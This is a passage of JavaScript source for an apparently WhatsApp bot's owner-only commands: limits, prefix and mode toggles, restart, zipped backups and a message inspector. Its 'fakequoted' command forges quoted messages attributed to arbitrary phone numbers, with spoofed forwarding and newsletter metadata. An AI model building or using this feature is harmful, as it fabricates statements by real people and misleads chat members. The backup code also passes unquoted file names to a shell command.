            body: { text: `> 乂 *𝗦𝗜𝗦𝗧𝗘𝗠 𝗟𝗜𝗠𝗜𝗧*\n\n╭─[ ✦ *ꜱᴛᴀᴛᴜꜱ* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`${statusLimit}\`\n│ ⬡ ᴅᴇꜰᴀᴜʟᴛ ʟɪᴍɪᴛ : \`${getDefaultLimit()}\`\n╰─⬣\n\nᴘɪʟɪʜ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ.` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}limit on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}limit off` }) }
              ]
            }
          }
          const msgLimit = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: interactiveLimit
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgLimit.message, { messageId: msgLimit.key.id })
          await reactDone()
        }
        break
      }

      //---------------------[ SETLIMIT ] -----------------------\\

      case 'setlimit': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const argSetLimit = parseInt((text || '').trim())
        if (isNaN(argSetLimit) || argSetLimit < 0) return reply(sock, jid, `> ⬣ ᴄᴀʀᴀ: \`${prefix}setlimit 300\``, msg)
        const resultSet = setLimitAll(argSetLimit)
        await reply(sock, jid, `> ✅ *ꜱᴇᴍᴜᴀ ᴜꜱᴇʀ* ʟɪᴍɪᴛ ᴅɪꜱᴇᴛ ᴋᴇ \`${resultSet}\``, msg)
        await reactDone()
        break
      }

      //---------------------[ ADDLIMIT ] -----------------------\\

      case 'addlimit': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        // bisa addlimit untuk diri sendiri atau target
        const _mentionAddLimit = msg.message?.extendedTextMessage?.contextInfo?.mentionedJid?.[0]
        const _quotedAddLimit = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        let targetAddLimit = sender
        let amountAddLimitText = text
        if (_quotedAddLimit) {
          targetAddLimit = msg.message?.extendedTextMessage?.contextInfo?.participant || sender
          amountAddLimitText = text
        } else if (_mentionAddLimit) {
          targetAddLimit = _mentionAddLimit
          // ambil angka dari text setelah mention dihapus
          amountAddLimitText = text.replace(/@[0-9]+/g,'').trim()
        }
        const amountAddLimit = parseInt((amountAddLimitText || '').trim())
        if (isNaN(amountAddLimit) || amountAddLimit <= 0) return reply(sock, jid, `> ⬣ ᴄᴀʀᴀ: \`${prefix}addlimit 50\` ᴀᴛᴀᴜ \`${prefix}addlimit @user 50\``, msg)
        const newLimitAdd = addLimitUser(targetAddLimit, amountAddLimit)
        await reply(sock, jid, `> ✅ ʟɪᴍɪᴛ @${targetAddLimit.split('@')[0]} ᴅɪᴛᴀᴍʙᴀʜ \`+${amountAddLimit}\`, ꜱɪꜱᴀ: \`${newLimitAdd}\``, msg)
        await reactDone()
        break
      }

      //---------------------[ DELLIMIT ] -----------------------\\

      case 'dellimit': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const _mentionDelLimit = msg.message?.extendedTextMessage?.contextInfo?.mentionedJid?.[0]
        const _quotedDelLimit = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        let targetDelLimit = sender
        let amountDelLimitText = text
        if (_quotedDelLimit) {
          targetDelLimit = msg.message?.extendedTextMessage?.contextInfo?.participant || sender
        } else if (_mentionDelLimit) {
          targetDelLimit = _mentionDelLimit
          amountDelLimitText = text.replace(/@[0-9]+/g,'').trim()
        }
        const amountDelLimit = parseInt((amountDelLimitText || '').trim())
        if (isNaN(amountDelLimit) || amountDelLimit <= 0) return reply(sock, jid, `> ⬣ ᴄᴀʀᴀ: \`${prefix}dellimit 50\` ᴀᴛᴀᴜ \`${prefix}dellimit @user 50\``, msg)
        const newLimitDel = delLimitUser(targetDelLimit, amountDelLimit)
        await reply(sock, jid, `> ✅ ʟɪᴍɪᴛ @${targetDelLimit.split('@')[0]} ᴅɪᴋᴜʀᴀɴɢɪ \`-${amountDelLimit}\`, ꜱɪꜱᴀ: \`${newLimitDel}\``, msg)
        await reactDone()
        break
      }

      //---------------------[ CEKLIMIT ] -----------------------\\

      case 'ceklimit': {
        const userLimitCek = getLimit(sender)
        const limitStatusCek = isLimitEnabled() ? 'ᴀᴋᴛɪꜰ' : 'ɴᴏɴᴀᴋᴛɪꜰ'
        await reply(sock, jid, `> 乂 *ᴄᴇᴋ ʟɪᴍɪᴛ*\n\n╭─[ ✦ *ɪɴꜰᴏ ʟɪᴍɪᴛ* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`${limitStatusCek}\`\n│ ⬡ ꜱɪꜱᴀ ʟɪᴍɪᴛ : \`${userLimitCek}\`\n╰─⬣`, msg)
        await reactDone()
        break
      }

      //---------------------[ PREFIX ] -----------------------\\

      case 'prefix': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const argPrefix = (text || '').trim().toLowerCase()

        if (argPrefix === 'on') {
          setPrefixMode(true)
          const interactivePfxOn = {
            body: { text: `> 乂 *𝗣𝗥𝗘𝗙𝗜𝗫 𝗠𝗢𝗗𝗘*\n\n╭─[ ✦ *𝗦𝗧𝗔𝗧𝗨𝗦* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴡᴀᴊɪʙ ᴘʀᴇꜰɪx ✅\`\n│ ⬡ ᴘʀᴇꜰɪx : \`${prefix}\`\n│ ⬡ ꜱᴇᴍᴜᴀ ᴘᴇʀɪɴᴛᴀʜ ʜᴀʀᴜꜱ ᴅɪᴀᴡᴀʟɪ \`${prefix}\`\n╰─⬣` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}prefix on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}prefix off` }) }
              ]
            }
          }
          const msgPfxOn = generateWAMessageFromContent(jid, { viewOnceMessage: { message: { messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 }, interactiveMessage: interactivePfxOn } } }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgPfxOn.message, { messageId: msgPfxOn.key.id })
        } else if (argPrefix === 'off') {
          setPrefixMode(false)
          const interactivePfxOff = {
            body: { text: `> 乂 *𝗣𝗥𝗘𝗙𝗜𝗫 𝗠𝗢𝗗𝗘*\n\n╭─[ ✦ *𝗦𝗧𝗔𝗧𝗨𝗦* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴛᴀɴᴘᴀ ᴘʀᴇꜰɪx ❌\`\n│ ⬡ ʙᴏᴛ ʙɪꜱᴀ ᴅɪᴘᴀɴɢɢɪʟ ᴛᴀɴᴘᴀ \`${prefix}\`\n│ ⬡ ʟᴀɴɢꜱᴜɴɢ ᴋᴇᴛɪᴋ ɴᴀᴍᴀ ᴄᴏᴍᴍᴀɴᴅ ᴀᴊᴀ\n╰─⬣` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}prefix on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}prefix off` }) }
              ]
            }
          }
          const msgPfxOff = generateWAMessageFromContent(jid, { viewOnceMessage: { message: { messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 }, interactiveMessage: interactivePfxOff } } }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgPfxOff.message, { messageId: msgPfxOff.key.id })
        } else {
          // Tampilkan status
          const currentPfxMode = isPrefixRequired()
          const statusPfx = currentPfxMode ? 'ᴡᴀᴊɪʙ ᴘʀᴇꜰɪx ✅' : 'ᴛᴀɴᴘᴀ ᴘʀᴇꜰɪx ❌'
          const descPfx = currentPfxMode
            ? `ʙᴏᴛ ʜᴀɴʏᴀ ʀᴇꜱᴘᴏɴ ᴋᴀʟᴀᴜ ᴍᴇꜱꜱᴀɢᴇ ᴅɪᴀᴡᴀʟɪ \`${prefix}\``
            : `ʙᴏᴛ ʙɪꜱᴀ ᴅɪᴘᴀɴɢɢɪʟ ᴛᴀɴᴘᴀ ᴘʀᴇꜰɪx, ᴄᴜᴋᴜᴘ ᴋᴇᴛɪᴋ ɴᴀᴍᴀ ᴄᴏᴍᴍᴀɴᴅ`
          const interactivePfx = {
            body: { text: `> 乂 *𝗣𝗥𝗘𝗙𝗜𝗫 𝗠𝗢𝗗𝗘*\n\n╭─[ ✦ *𝗦𝗧𝗔𝗧𝗨𝗦* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`${statusPfx}\`\n│ ⬡ ᴘʀᴇꜰɪx : \`${prefix}\`\n│ ⬡ ${descPfx}\n╰─⬣\n\nᴘɪʟɪʜ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴɢᴜʙᴀʜ.` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}prefix on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}prefix off` }) }
              ]
            }
          }
          const msgPfx = generateWAMessageFromContent(jid, { viewOnceMessage: { message: { messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 }, interactiveMessage: interactivePfx } } }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgPfx.message, { messageId: msgPfx.key.id })
        }
        await reactDone()
        break
      }

      //---------------------[ SETPREFIX ] -----------------------\\

      case 'setprefix': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const newPrefixArg = (text || '').trim()
        if (!newPrefixArg) {
          return reply(sock, jid, `> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴄᴏɴᴛᴏʜ : \`${prefix}setprefix !\`\n> ⬡ ᴘʀᴇꜰɪx ꜱᴀᴀᴛ ɪɴɪ : \`${prefix}\``, msg)
        }
        if (newPrefixArg.length > 5) {
          return reply(sock, jid, '> ⬣ ᴘʀᴇꜰɪx ᴛᴇʀʟᴀʟᴜ ᴘᴀɴᴊᴀɴɢ, ᴍᴀᴋꜱ 5 ᴋᴀʀᴀᴋᴛᴇʀ.', msg)
        }
        const updatedPrefix = setGlobalPrefix(newPrefixArg)
        await reply(sock, jid, `> ✅ ᴘʀᴇꜰɪx ʙᴏᴛ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴜʙᴀʜ ᴋᴇ : \`${updatedPrefix}\`\n> ⬡ ʙᴇʀʟᴀᴋᴜ ᴅɪ ꜱᴇᴍᴜᴀ ᴄʜᴀᴛ, ᴄᴏɴᴛᴏʜ : \`${updatedPrefix}menu\``, msg)
        await reactDone()
        break
      }

      //---------------------[ SELF / PUBLIC ] -----------------------\\

      case 'self':
      case 'public': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        // Ketik langsung ".self" / ".public" buat set mode langsung,
        // atau ".self on/off" / ".public on/off" -- semuanya setara,
        // karena cuma ada 2 mode yang saling eksklusif.
        const argMode = (text || '').trim().toLowerCase()
        if (cmd === 'self' && (argMode === '' || argMode === 'on')) {
          setBotMode('self')
          await reply(sock, jid, `> ✅ ᴍᴏᴅᴇ ʙᴏᴛ : \`SELF\`\n> ⬡ ᴄᴜᴍᴀ ᴏᴡɴᴇʀ ʏᴀɴɢ ʙɪꜱᴀ ᴍᴀᴋᴀɪ ʙᴏᴛ ꜱᴇᴋᴀʀᴀɴɢ.`, msg)
          await reactDone()
        } else if (cmd === 'public' && (argMode === '' || argMode === 'on')) {
          setBotMode('public')
          await reply(sock, jid, `> ✅ ᴍᴏᴅᴇ ʙᴏᴛ : \`PUBLIC\`\n> ⬡ ꜱᴇᴍᴜᴀ ᴏʀᴀɴɢ ʙɪꜱᴀ ᴍᴀᴋᴀɪ ʙᴏᴛ ꜱᴇᴋᴀʀᴀɴɢ.`, msg)
          await reactDone()
        } else if (argMode === 'off') {
          // ".self off" atau ".public off" -- dua-duanya balik ke public,
          // karena cuma ada 2 mode yang saling eksklusif.
          setBotMode('public')
          await reply(sock, jid, `> ❌ ᴍᴏᴅᴇ \`${cmd.toUpperCase()}\` ᴅɪᴍᴀᴛɪᴋᴀɴ.\n> ⬡ ᴍᴏᴅᴇ ʙᴏᴛ ꜱᴇᴋᴀʀᴀɴɢ : \`PUBLIC\``, msg)
          await reactDone()
        } else {
          const currentMode = getBotMode()
          const statusModeText = currentMode === 'self' ? 'SELF ✅' : 'PUBLIC ✅'
          const interactiveMode = {
            body: { text: `> 乂 *ATUR MODE BOT*\n\n╭─[ ✦ *MODE BOT* ]\n│ ⬡ ᴍᴏᴅᴇ ꜱᴀᴀᴛ ɪɴɪ : \`${statusModeText}\`\n╰─⬣\n\nᴘɪʟɪʜ ᴛᴏᴍʙᴏʟ ᴜɴᴛᴜᴋ ᴜʙᴀʜ ᴍᴏᴅᴇ ʙᴏᴛ.` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '🔒 SELF', id: `${prefix}self on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '🌐 PUBLIC', id: `${prefix}public on` }) }
              ]
            }
          }
          const msgMode = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: interactiveMode
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgMode.message, { messageId: msgMode.key.id })
          await reactDone()
        }
        break
      }

      //---------------------[ RESTART ] -----------------------\\

      case 'restart': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        await reply(sock, jid, `> ⬣ ᴍᴇʀᴇꜱᴛᴀʀᴛ ʙᴏᴛ... 🔄`, msg)
        await reactDone()
        setTimeout(() => process.exit(0), 1200)
        break
      }

      //---------------------[ BACKUP ] -----------------------\\

      case 'backup': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        try {
          const backupDir = './backup'
          if (!existsSync(backupDir)) mkdirSync(backupDir, { recursive: true })
          const ts = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19)
          const dbDir = './database'
          const dbFiles = readdirSync(dbDir).filter(f => f.endsWith('.json') || f.endsWith('.js'))
          for (const f of dbFiles) {
            copyFileSync(`${dbDir}/${f}`, `${backupDir}/${ts}_${f}`)
          }

          // zip semua file project (kecuali node_modules, session, lock files)
          const lsRaw = execSync('ls').toString().trim().split('\n')
            .filter(f => f && f !== 'node_modules' && f !== 'session' && f !== 'package-lock.json' && f !== 'yarn.lock' && f !== 'Backup.zip')
          execSync(`zip -r Backup.zip ${lsRaw.join(' ')}`)

          const ownerJid = config.ownerNumber[0] + '@s.whatsapp.net'
          await sock.sendMessage(ownerJid, {
            document: readFileSync('./Backup.zip'),
            mimetype: 'application/zip',
            fileName: `Backup_${ts}.zip`,
            caption: `> 乂 *ʙᴀᴄᴋᴜᴘ*\n\n╭─[ ✦ *ʙᴀᴄᴋᴜᴘ ꜱᴇʟᴇꜱᴀɪ* ]\n│ ⬡ ᴡᴀᴋᴛᴜ : \`${ts}\`\n│ ⬡ ꜰɪʟᴇ ᴅʙ : \`${dbFiles.length} ꜰɪʟᴇ\`\n╰─⬣`
          }, { quoted: msg })

          execSync('rm -rf Backup.zip')

          if (jid !== ownerJid) {
            await reply(sock, jid, `> ✅ *ʙᴀᴄᴋᴜᴘ ᴅɪᴋɪʀɪᴍ* ᴋᴇ ᴏᴡɴᴇʀ.\n> ⬡ ᴡᴀᴋᴛᴜ : \`${ts}\``, msg)
          }
          await reactDone()
        } catch (e) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ ʙᴀᴄᴋᴜᴘ*\n\`\`\`\n${e.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ SETBACKUP ] -----------------------\\

      case 'setbackup': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const argSetBak = (text || '').trim().toLowerCase()

        if (argSetBak === 'off') {
          if (global._autoBackupTimer) {
            clearInterval(global._autoBackupTimer)
            global._autoBackupTimer = null
            global._autoBackupInterval = 0
          }
          return reply(sock, jid, `> ✅ ᴀᴜᴛᴏ ʙᴀᴄᴋᴜᴘ ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ.`, msg)
        }

        const hoursSet = parseFloat(argSetBak)
        if (isNaN(hoursSet) || hoursSet <= 0) {
          const currentInfo = global._autoBackupInterval
            ? `⬡ ꜱᴀᴀᴛ ɪɴɪ: ꜱᴇᴛɪᴀᴘ \`${global._autoBackupInterval}ʜ\``
            : `⬡ ꜱᴀᴀᴛ ɪɴɪ: \`ᴏꜰꜰ\``
          return reply(sock, jid, `> ⬣ *ꜱᴇᴛʙᴀᴄᴋᴜᴘ*\n\n╭─[ ✦ *ꜰᴏʀᴍᴀᴛ* ]\n│ ⬡ \`${prefix}setbackup 6\` → ᴛɪᴀᴘ 6 ᴊᴀᴍ\n│ ⬡ \`${prefix}setbackup 24\` → ᴛɪᴀᴘ 24 ᴊᴀᴍ\n│ ⬡ \`${prefix}setbackup off\` → ᴍᴀᴛɪᴋᴀɴ\n│ ${currentInfo}\n╰─⬣`, msg)
        }

        if (global._autoBackupTimer) clearInterval(global._autoBackupTimer)

        const intervalMs = hoursSet * 60 * 60 * 1000
        global._autoBackupInterval = hoursSet
        global._autoBackupTimer = setInterval(async () => {
          try {
            const backupDir = './backup'
            if (!existsSync(backupDir)) mkdirSync(backupDir, { recursive: true })
            const ts = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19)
            const dbDir = './database'
            const dbFiles = readdirSync(dbDir).filter(f => f.endsWith('.json') || f.endsWith('.js'))
            for (const f of dbFiles) copyFileSync(`${dbDir}/${f}`, `${backupDir}/${ts}_${f}`)
            await reply(sock, jid, `> 乂 *ᴀᴜᴛᴏ ʙᴀᴄᴋᴜᴘ* ꜱᴇʟᴇꜱᴀɪ — ${ts} (${dbFiles.length} ꜰɪʟᴇ)`, msg)
          } catch (e) { /* silent fail */ }
        }, intervalMs)

        await reply(sock, jid, `> 乂 *ꜱᴇᴛʙᴀᴄᴋᴜᴘ*\n\n╭─[ ✦ *ᴀᴋᴛɪꜰ* ]\n│ ⬡ ɪɴᴛᴇʀᴠᴀʟ : ꜱᴇᴛɪᴀᴘ \`${hoursSet} ᴊᴀᴍ\`\n│ ⬡ ʙᴀᴄᴋᴜᴘ ᴘᴇʀᴛᴀᴍᴀ ꜱᴇᴛᴇʟᴀʜ ${hoursSet}ʜ\n╰─⬣\n\n> ⌁ ɢᴜɴᴀᴋᴀɴ \`${prefix}setbackup off\` ᴜɴᴛᴜᴋ ᴍᴀᴛɪᴋᴀɴ.`, msg)
        await reactDone()
        break
      }

      //---------------------[ AUTOBACKUP ] -----------------------\\

      case 'autobackup': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const argAutoBak = (text || '').trim().toLowerCase()

        if (argAutoBak === 'off') {
          if (global._autoBackupTimer) {
            clearInterval(global._autoBackupTimer)
            global._autoBackupTimer = null
            global._autoBackupInterval = 0
          }
          return reply(sock, jid, `> ✅ ᴀᴜᴛᴏ ʙᴀᴄᴋᴜᴘ ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ.`, msg)
        }

        const hoursAuto = parseFloat(argAutoBak) || 24
        if (global._autoBackupTimer) clearInterval(global._autoBackupTimer)

        const intervalMsAuto = hoursAuto * 60 * 60 * 1000
        global._autoBackupInterval = hoursAuto
        global._autoBackupTimer = setInterval(async () => {
          try {
            const backupDir = './backup'
            if (!existsSync(backupDir)) mkdirSync(backupDir, { recursive: true })
            const ts = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19)
            const dbDir = './database'
            const dbFiles = readdirSync(dbDir).filter(f => f.endsWith('.json') || f.endsWith('.js'))
            for (const f of dbFiles) copyFileSync(`${dbDir}/${f}`, `${backupDir}/${ts}_${f}`)
            await reply(sock, jid, `> 乂 *ᴀᴜᴛᴏ ʙᴀᴄᴋᴜᴘ* ꜱᴇʟᴇꜱᴀɪ — ${ts} (${dbFiles.length} ꜰɪʟᴇ)`, msg)
          } catch (e) { /* silent fail */ }
        }, intervalMsAuto)

        await reply(sock, jid, `> 乂 *ᴀᴜᴛᴏʙᴀᴄᴋᴜᴘ*\n\n╭─[ ✦ *ᴀᴋᴛɪꜰ* ]\n│ ⬡ ɪɴᴛᴇʀᴠᴀʟ : ꜱᴇᴛɪᴀᴘ \`${hoursAuto} ᴊᴀᴍ\`\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴊᴀʟᴀɴ ✅\`\n╰─⬣\n\n> ⌁ ɢᴜɴᴀᴋᴀɴ \`${prefix}autobackup off\` ᴜɴᴛᴜᴋ ꜱᴛᴏᴘ.`, msg)
        await reactDone()
        break
      }

      //---------------------[ FAKEQUOTED / FQ ] -----------------------\\

      case 'fakequoted':
      case 'fq': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        // Format: .fq nomor|teks pesan quoted|teks pesan bot (opsional)
        // Contoh: .fq 628111|Hai kak ini pesannya
        // Contoh full: .fq 628111|Isi quote|Balas bot ini
        const fqParts = (text || '').split('|')
        if (fqParts.length < 2) {
          const fqHelp = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: {
                  body: { text: `> 乂 *ꜰᴀᴋᴇ ǫᴜᴏᴛᴇᴅ*\n\n╭─[ ✦ *ꜰᴏʀᴍᴀᴛ* ]\n│ ⬡ \`${prefix}fq nomor|teks_quote\`\n│ ⬡ \`${prefix}fq nomor|teks_quote|balas_bot\`\n╰─⬣\n\n╭─[ ✦ *ᴄᴏɴᴛᴏʜ* ]\n│ ⬡ \`${prefix}fq 628111|Halo ini pesan quoted\`\n│ ⬡ \`${prefix}fq 628111|Quoted text|Ini balas botnya\`\n╰─⬣` },
                  footer: { text: `𝗙𝗤 — ${config.botName}` },
                  nativeFlowMessage: { buttons: [] }
                }
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, fqHelp.message, { messageId: fqHelp.key.id })
          break
        }

        const fqNumber = fqParts[0].trim().replace(/[^0-9]/g, '') + '@s.whatsapp.net'
        const fqQuoteText = fqParts[1]?.trim() || '...'
        const fqReplyText = fqParts[2]?.trim() || null

        // Generate fake message ID yang valid
        const fqMsgId = Array.from({ length: 16 }, () =>
          '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ'[Math.floor(Math.random() * 36)]
        ).join('')

        // Buat quoted message object
        const fqQuotedObj = {
          key: {
            remoteJid: jid,
            fromMe: false,
            id: fqMsgId,
            participant: fqNumber
          },
          message: {
            extendedTextMessage: {
              text: fqQuoteText,
              contextInfo: {
                isForwarded: false,
                forwardingScore: 0
              }
            }
          }
        }

        // Pesan balas dari bot (kalau ada teks reply, pakai itu; kalau gak ada, pakai teks keren default)
        const fqBotText = fqReplyText || `> ᴍᴇꜱꜱᴀɢᴇ ᴅᴇʟɪᴠᴇʀᴇᴅ ᴠɪᴀ ${config.botName}`

        // Kirim sebagai interactiveMessage biar keren dengan newsletter forward
        const fqInteractive = generateWAMessageFromContent(jid, {
          viewOnceMessage: {
            message: {
              messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
              interactiveMessage: {
                body: { text: fqBotText },
                footer: { text: `✦ ${config.botName}` },
                contextInfo: {
                  quotedMessage: fqQuotedObj.message,
                  stanzaId: fqMsgId,
                  participant: fqNumber,
                  remoteJid: jid,
                  isForwarded: true,
                  forwardingScore: 9999999,
                  forwardedNewsletterMessageInfo: {
                    newsletterJid: config.channelId,
                    newsletterName: config.channelName,
                    serverMessageId: 143
                  }
                },
                nativeFlowMessage: { buttons: [] }
              }
            }
          }
        }, { quoted: fakeEventCombo, userJid: sock.user.jid })

        await sock.relayMessage(jid, fqInteractive.message, { messageId: fqInteractive.key.id })
        await reactDone()
        break
      }

      //---------------------[ SIMILARITY ] -----------------------\\

      case 'similarity': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const arg = (text || '').trim().toLowerCase()
        if (arg === 'on') {
          setSimilarityEnabled(true)
          await reply(sock, jid, '> ✅ ꜱɪᴍɪʟᴀʀɪᴛʏ ꜱᴜᴅᴀʜ `ᴅɪᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else if (arg === 'off') {
          setSimilarityEnabled(false)
          await reply(sock, jid, '> ❌ ꜱɪᴍɪʟᴀʀɪᴛʏ ꜱᴜᴅᴀʜ `ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else {
          const status = isSimilarityEnabled() ? 'ᴀᴋᴛɪꜰ ✅' : 'ɴᴏɴᴀᴋᴛɪꜰ ❌'
          const interactiveSimilarity = {
            body: { text: `> 乂 *𝗦𝗜𝗠𝗜𝗟𝗔𝗥𝗜𝗧𝗬*\n\n╭─[ ✦ *𝗦𝗧𝗔𝗧𝗨𝗦* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`${status}\`\n╰─⬣\n\nᴘɪʟɪʜ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴɢᴜʙᴀʜ.` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              messageParamsJson: JSON.stringify({}),
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}similarity on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}similarity off` }) }
              ]
            }
          }
          const msgSimilarity = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: interactiveSimilarity
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgSimilarity.message, { messageId: msgSimilarity.key.id })
          await reactDone()
        }
        break
      }

      //---------------------[ INSPECT / CEK / DECODE / RAWMSG ] -----------------------\\

      case 'inspect':
      case 'cek':
      case 'decode':
      case 'rawmsg': {
        // Ambil contextInfo dari SEMUA tipe pesan yang mungkin
        const _msgVals = Object.values(msg.message || {})
        const ctxInfo = _msgVals.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quoted = ctxInfo?.quotedMessage || null

        if (!quoted) {
          return reply(sock, jid, `> ⬣ *ɪɴꜱᴘᴇᴄᴛ*\n> ⬡ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ᴀᴘᴀᴘᴜɴ ᴅᴇɴɢᴀɴ \`${prefix}inspect\`\n> ⬡ ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴜʀᴀɪᴋᴀɴ ꜱᴛʀᴜᴋᴛᴜʀ ᴘᴇꜱᴀɴ ɪᴛᴜ.`, msg)
        }

        const msgType = Object.keys(quoted).filter(k => k !== 'messageContextInfo' && k !== 'senderKeyDistributionMessage')[0] || 'unknown'
        const msgObj = quoted[msgType] || {}

        // Ekstrak semua info penting
        const lines = []

        // === TYPE ===
        lines.push(`╭─[ ✦ *𝗜𝗡𝗦𝗣𝗘𝗖𝗧 𝗣𝗘𝗦𝗔𝗡* ]`)
        lines.push(`│ ⬡ ᴛɪᴘᴇ : \`${msgType}\``)

        // === SENDER dari contextInfo quoted (resolve lid → jid) ===
        const rawQuotedSender = ctxInfo?.participant || ctxInfo?.remoteJid || '-'
        const quotedSender = rawQuotedSender !== '-' ? await normalizeLid(sock, rawQuotedSender) : '-'
        lines.push(`│ ⬡ ᴘᴇɴɢɪʀɪᴍ : @${quotedSender.split('@')[0]}`)
        lines.push(`│`)

        // === ISI PESAN ===
        const textContent = msgObj.text || msgObj.caption || msgObj.body?.text || msgObj.body || msgObj.hydratedContentText || ''
        if (textContent) {
          const trimmed = String(textContent).slice(0, 300)
          lines.push(`│ ⬡ *𝗜𝗦𝗜 𝗣𝗘𝗦𝗔𝗡*`)
          lines.push(`│ ${trimmed.split('\n').join('\n│ ')}`)
          lines.push(`│`)
        }

        // === MEDIA ===
        const mediaKey = msgObj.mediaKey || msgObj.fileEncSha256 ? true : false
        if (mediaKey) {
          lines.push(`│ ⬡ *𝗠𝗘𝗗𝗜𝗔*`)
          if (msgObj.mimetype) lines.push(`│ ⬡ ᴍɪᴍᴇ : \`${msgObj.mimetype}\``)
          if (msgObj.fileLength) lines.push(`│ ⬡ ᴜᴋᴜʀᴀɴ : \`${(Number(msgObj.fileLength) / 1024).toFixed(1)} KB\``)
          if (msgObj.seconds) lines.push(`│ ⬡ ᴅᴜʀᴀꜱɪ : \`${msgObj.seconds}ꜱ\``)
